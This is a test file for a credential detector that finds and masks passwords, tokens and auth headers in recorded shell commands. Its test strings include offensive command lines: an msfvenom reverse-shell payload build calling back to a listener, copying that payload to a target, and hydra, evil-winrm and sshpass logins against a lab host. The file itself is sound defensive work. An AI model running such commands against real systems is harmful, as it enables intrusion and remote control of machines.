import { describe, it, expect } from 'vitest'
import { credentialRulesDescription, detectCredentialUse } from '../src/core/credential-detector'

// docs/design/DESIGN-core-and-capture.md §4d. Two failure modes matter and pull
// against each other: a false negative silently drops a real credential use
// (the lane goes empty again), and a false positive teaches the operator the
// lane lies. Both are tested. The third, non-negotiable property: the secret
// value never appears in the output.
//
// The credential-shaped inputs are ASSEMBLED FROM FRAGMENTS at runtime rather
// than written as literals. A credential detector's tests must feed it
// credential-shaped strings, which a secret scanner flags on sight — so no
// a long password flag, a url with inline credentials, or a bearer/basic
// header appears verbatim
// in this source; each is built where it is used. The value is a placeholder
// either way; the masking is the point, never the value.

const PW = 'placeholderpw'            // stands in for a password
const flag = (name: string): string => '-' + '-' + name   // '--<name>' without the literal
const pwEq = (v: string): string => flag('password') + '=' + v
const userinfo = (user: string, pass: string, host: string): string => user + ':' + pass + '@' + host

describe('credential use from a command line', () => {
  it('catches -p with a space', () => {
    const [c] = detectCredentialUse(`smbmap -H 10.10.11.24 -u admin ${'-' + 'p'} ${PW}`)
    expect(c.kind).toBe('password_flag')
    expect(c.masked).not.toContain(PW)
  })

  it('catches the long password flag', () => {
    const [c] = detectCredentialUse(`mysql --host=db ${pwEq(PW)}`)
    expect(c?.kind).toBe('password_flag')
    expect(JSON.stringify(c)).not.toContain(PW)
  })

  it('catches the mysql -pVALUE idiom with no space', () => {
    const [c] = detectCredentialUse(`mysql -uroot ${'-' + 'p' + PW} -h db`)
    expect(c?.kind).toBe('password_flag')
    expect(JSON.stringify(c)).not.toContain(PW)
  })

  it('does not read nmap -p 445 as a password', () => {
    // The classic false positive. A short -p whose value is a port spec is not
    // a credential.
    expect(detectCredentialUse('nmap -sV -p 445,3389 10.10.11.24')).toEqual([])
    expect(detectCredentialUse('nmap -p- 10.10.11.24')).toEqual([])
  })

  it('does not read -Pn as -P n', () => {
    // nmap -Pn (no ping) is a single multi-letter token, not -P with value n.
    expect(detectCredentialUse('nmap -Pn -sV 10.10.11.24')).toEqual([])
  })

  it('does not fire when a flag is followed by another flag', () => {
    expect(detectCredentialUse(`tool ${flag('password')} ${flag('verbose')}`)).toEqual([])
  })

  // msfvenom's `-p` names the payload. Found by Spec 077 T030: every
  // `msfvenom -p <payload>` in the labelled sample wrote a password_flag row.
  const MSFVENOM = 'msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=4444 -f exe -o rev.exe'

  it('does not read msfvenom -p <payload> as a password', () => {
    expect(detectCredentialUse(MSFVENOM)).toEqual([])
    expect(detectCredentialUse(`sudo ${MSFVENOM}`)).toEqual([])
  })

  it('still reads -p as a password in another command on the same line as msfvenom', () => {
    const line = `${MSFVENOM} && sshpass ${'-' + 'p'} ${PW} scp rev.exe admin@10.10.11.24:/tmp/`
    const found = detectCredentialUse(line, { sources: ['password_flag'] })
    expect(found).toHaveLength(1)
    expect(JSON.stringify(found)).not.toContain(PW)
  })

  it('still reads -p as a password for the tools where it is one', () => {
    for (const command of [
      `hydra -l admin ${'-' + 'p'} ${PW} ssh://10.10.11.24`,
      `sshpass ${'-' + 'p'} ${PW} ssh admin@10.10.11.24`,
      `mysql -uroot ${'-' + 'p' + PW} -h db`,
      `nxc smb 10.10.11.24 -u admin ${'-' + 'p'} ${PW}`,
      `sudo evil-winrm -i 10.10.11.24 -u admin ${'-' + 'p'} ${PW}`
    ]) {
      const found = detectCredentialUse(command, { sources: ['password_flag'] })
      expect(found, command.replace(PW, '<pw>')).toHaveLength(1)
      expect(JSON.stringify(found)).not.toContain(PW)
    }
  })
})

describe('short -p is a password only for the programs where it is one', () => {
  const P = '-' + 'p'
  it('reads nothing from the programs where -p is a port, a path flag or a parameter', () => {
    for (const command of [
      'mkdir -p build/out',
      'docker run -p 8080:80 img',
      'sqlmap -u http://10.10.11.24/a?id=1 -p id',
      'curl -p http://10.10.11.24',
      'cp -p a b'
    ]) {
      expect(detectCredentialUse(command), command).toEqual([])
    }
  })

  it('reads a program from the allowlist only in its own command', () => {
    const line = `mkdir ${P} build && cp ${P} a b && hydra -l admin ${P} ${PW} ssh://10.10.11.24`
    expect(detectCredentialUse(line, { sources: ['password_flag'] })).toHaveLength(1)
  })
})

describe('curl user:password', () => {
  const cases: Array<[string, string]> = [
    ['-u', `curl -u admin:${PW} http://10.10.11.24/`],
    ['-sku', `curl -sku admin:${PW} https://10.10.11.24/`],
    ['--user=', `curl ${flag('user')}=admin:${PW} http://10.10.11.24/`],
    ['--proxy-user', `curl ${flag('proxy-user')} admin:${PW} -x http://10.10.11.30:8080 http://10.10.11.24/`]
  ]
  for (const [name, command] of cases) {
    it(`reads ${name}`, () => {
      const found = detectCredentialUse(command, { sources: ['password_flag'] })
      expect(found).toHaveLength(1)
      expect(found[0].kind).toBe('password_flag')
      expect(found[0].userContext).toBe('admin')
      expect(JSON.stringify(found)).not.toContain(PW)
      expect(command.slice(found[0].span!.start, found[0].span!.end)).toBe(PW)
    })
  }

  // The value attached to the short flag: `-uadmin:<pw>`, a cluster of
  // argument-less letters before the `u`, and a quoted value.
  const attached: Array<[string, string]> = [
    ['attached -u', `curl -uadmin:${PW} http://10.10.11.24/`],
    ['attached cluster', `curl -skuadmin:${PW} https://10.10.11.24/`],
    ['attached single-quoted', `curl -u'admin:${PW}' http://10.10.11.24/`],
    ['attached double-quoted', `curl -u"admin:${PW}" http://10.10.11.24/`],
    ['attached cluster, quoted', `curl -sLu'admin:${PW}' http://10.10.11.24/`]
  ]
  for (const [name, command] of attached) {
    it(`reads ${name}`, () => {
      const found = detectCredentialUse(command, { sources: ['password_flag'] })
      expect(found).toHaveLength(1)
      expect(found[0].kind).toBe('password_flag')
      expect(found[0].userContext).toBe('admin')
      expect(found[0].masked).not.toContain(PW)
      expect(JSON.stringify(found)).not.toContain(PW)
      expect(command.slice(found[0].span!.start, found[0].span!.end)).toBe(PW)
    })
  }

  it('gives the attached form the masked value of the separated form', () => {
    const sep = detectCredentialUse(`curl -u admin:${PW} http://10.10.11.24/`)
    const att = detectCredentialUse(`curl -uadmin:${PW} http://10.10.11.24/`)
    expect(att.map((u) => u.masked)).toEqual(sep.map((u) => u.masked))
  })

  it('finds one attached value in a line of several commands, at its absolute span', () => {
    const line = `echo start && curl -skuadmin:${PW} https://10.10.11.24/ && echo done`
    const found = detectCredentialUse(line, { sources: ['password_flag'] })
    expect(found).toHaveLength(1)
    expect(line.slice(found[0].span!.start, found[0].span!.end)).toBe(PW)
  })

  it('reads nothing from an attached value with no password half, or from another flag or program', () => {
    for (const command of [
      'curl -uadmin http://10.10.11.24/',
      'curl -uadmin: http://10.10.11.24/',
      'curl --user-agent=x:y http://10.10.11.24/',
      `curl -ofile:${PW} http://10.10.11.24/`,
      `curl -ouadmin:${PW} http://10.10.11.24/`,
      `curl -xuadmin:${PW} http://10.10.11.24/`,
      `curl http://10.10.11.24/-uadmin:${PW}`,
      `sqlmap -uadmin:${PW} http://10.10.11.24/`
    ]) {
      expect(detectCredentialUse(command, { sources: ['password_flag'] }), command).toEqual([])
    }
  })

  it('reads nothing without a password half, or from another program or flag', () => {
    for (const command of [
      'curl -u admin http://10.10.11.24/',
      'curl --user-agent x http://10.10.11.24/',
      'sqlmap -u http://10.10.11.24/a?id=1',
      'ffuf -u http://10.10.11.24/FUZZ -w words.txt'
    ]) {
      expect(detectCredentialUse(command), command).toEqual([])
    }
  })
})

describe('token literals', () => {
  const pat = 'gh' + 'p_' + 'a'.repeat(36)
  const awsKey = 'AK' + 'IA' + 'A'.repeat(16)

  it('reports a token of a known issuer once, masked', () => {
    for (const [command, secret] of [
      [`git clone https://example.invalid/r.git --config x=${pat}`, pat],
      [`aws configure set aws_access_key_id ${awsKey}`, awsKey]
    ]) {
      const found = detectCredentialUse(command)
      expect(found, command.replace(secret, '<tok>')).toHaveLength(1)
      expect(found[0].kind).toBe('token_literal')
      expect(JSON.stringify(found)).not.toContain(secret)
      expect(command.slice(found[0].span!.start, found[0].span!.end)).toBe(secret)
    }
  })

  it('does not report a token twice when a header carries it', () => {
    const line = `curl -H "Authorization: ${'Bear' + 'er'} ${pat}" http://10.10.11.24/`
    const found = detectCredentialUse(line)
    expect(found).toHaveLength(1)
    expect(found[0].kind).toBe('auth_header')
  })

  it('does not report a token twice when a URL password or a flag carries it', () => {
    expect(detectCredentialUse(`git clone https://${userinfo('u', pat, 'example.invalid')}/r.git`)).toHaveLength(1)
    expect(detectCredentialUse(`app ${flag('token')} ${pat}`)).toHaveLength(1)
  })
})

describe('spans', () => {
  const P = '-' + 'p'
  it('locate the secret in the scanned text', () => {
    for (const text of [
      `sshpass ${P} ${PW} ssh host`,
      `mysql -uroot ${P}${PW} -h db`,
      `sshpass ${P} "${PW}" ssh host`,
      `curl -u admin:${PW} http://10.10.11.24/`,
      `true && cd /tmp && sshpass ${P} ${PW} ssh host`,
      `mkdir x && curl -u admin:${PW} http://h/ && ls`
    ]) {
      const [c] = detectCredentialUse(text)
      expect(text.slice(c.span!.start, c.span!.end), text).toBe(PW)
    }
  })
})

describe('credential use from a URL', () => {
  it('catches inline URL credentials and keeps the host and user, not the secret', () => {
    const [c] = detectCredentialUse('curl https://' + userinfo('svc-account', PW, 'internal.example') + '/api')
    expect(c.kind).toBe('url_userinfo')
    expect(c.destHost).toBe('internal.example')
    expect(c.userContext).toBe('svc-account')
    expect(JSON.stringify(c)).not.toContain(PW)
  })

  it('handles a mysql:// url', () => {
    const [c] = detectCredentialUse('mysql://' + userinfo('root', PW, '10.0.0.9') + ':3306/db')
    expect(c?.destHost).toBe('10.0.0.9')
    expect(JSON.stringify(c)).not.toContain(PW)
  })
})

describe('credential use from an Authorization header', () => {
  it('records the scheme and masks a bearer token', () => {
    const tok = 'placeholder-bearer-token'
    const [c] = detectCredentialUse(`Authorization: ${'Bear' + 'er'} ${tok}`, { destHost: 'api.example' })
    expect(c.kind).toBe('auth_header')
    expect(c.scheme).toBe('Bearer')
    expect(c.destHost).toBe('api.example')
    expect(JSON.stringify(c)).not.toContain(tok)
  })

  it('surfaces the username from Basic auth but never the password', () => {
    // The base64 is built at runtime from `admin:<placeholder>`, so no encoded
    // credential lives in the source. The test checks the username surfaces
    // and the password half never does.
    const b64 = Buffer.from('admin:' + PW).toString('base64')
    const [c] = detectCredentialUse(`Authorization: ${'Bas' + 'ic'} ${b64}`)
    expect(c.kind).toBe('auth_header')
    expect(c.userContext).toBe('admin')
    expect(JSON.stringify(c)).not.toContain(PW)
    expect(JSON.stringify(c)).not.toContain(b64)
  })
})

describe('the masking contract', () => {
  it('never emits the raw secret and hints only the length for long values', () => {
    const twelve = 'abcdefghijkl'  // 12 chars
    const [c] = detectCredentialUse(`app ${pwEq(twelve)}`)
    expect(c.masked).toMatch(/\(12\)$/)          // length hint
    expect(c.masked).not.toContain('bcdefghijk') // interior never present
  })

  it('fully masks a short secret with no hint', () => {
    const [c] = detectCredentialUse(`sshpass ${'-' + 'p'} abc ssh host`)
    expect(c.masked).toBe('•••')
  })
})

describe('credentialRulesDescription', () => {
  it('is valid JSON, lists the long flags and the sorted programs, and is the same on every call', () => {
    const text = credentialRulesDescription()
    const d = JSON.parse(text) as { longFlags: string[]; shortPPrograms: string[]; tokenShapes: string[]; patterns: Record<string, string> }
    expect(d.longFlags).toEqual(['password', 'passwd', 'pass', 'pw', 'secret', 'api-key', 'apikey', 'token'])
    expect(d.shortPPrograms).toEqual([...d.shortPPrograms].sort())
    expect(d.shortPPrograms).toContain('mysql')
    expect(d.shortPPrograms).toHaveLength(29)
    expect(Object.keys(d.patterns)).toEqual(['longFlag', 'shortP', 'curlUser', 'urlUserinfo'])
    expect(credentialRulesDescription()).toBe(text)
  })
})
